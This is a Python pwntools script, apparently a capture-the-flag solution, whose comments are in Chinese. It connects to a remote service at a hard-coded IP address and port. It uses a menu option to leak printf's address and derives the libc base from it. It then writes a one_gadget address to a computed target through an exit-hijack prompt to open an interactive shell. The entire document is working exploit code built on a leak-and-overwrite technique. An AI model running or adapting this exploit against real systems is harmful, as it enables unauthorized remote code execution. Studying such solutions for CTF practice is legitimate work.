from pwn import *

# 开启调试模式，你可以看到程序所有的输入输出
context.log_level = 'debug'
context.arch = 'amd64'

host = '202.112.238.82'
port = 33618

# 尝试第一个 one_gadget 偏移
gadget_offset = 0xebcf1 

def pwn():
    io = remote(host, port)
    
    # 使用 partial 匹配，防止因为前面的 Emoji 🧧 导致匹配失败
    io.sendlineafter(b"nickname:", b"kk")
    io.sendlineafter(b"passphrase:", b"password123")
    
    # 选菜单 2 触发泄露
    io.sendlineafter(b">", b"2")
    
    # 接收泄露
    io.recvuntil(b"printf @ ")
    leak_str = io.recvuntil(b" ", drop=True).decode()
    printf_addr = int(leak_str, 16)
    
    # 计算 libc 基址 (根据你之前成功的 0x606f0 偏移)
    libc_base = printf_addr - 0x606f0
    print(f"\n\n[!!!] Libc base found: {hex(libc_base)}\n")
    
    # 计算目标和 Payload
    target_addr = libc_base + 0x2169f8
    shell_addr = libc_base + gadget_offset
    
    # 选菜单 3 进入退出劫持逻辑
    io.sendlineafter(b">", b"3")
    
    # 根据 GDB 里的 "Lucky address: a33" 观察，这里可能不需要输入 '0x' 前缀
    # 我们尝试直接发送去掉 0x 的十六进制字符串
    target_hex = hex(target_addr)[2:] 
    io.sendlineafter(b"address:", target_hex.encode())
    
    # 发送 64 位的小端序地址
    io.sendlineafter(b"payload:", p64(shell_addr))
    
    print("\n[+] Triggering shell... If it works, type 'ls' below:")
    io.interactive()

if __name__ == "__main__":
    pwn()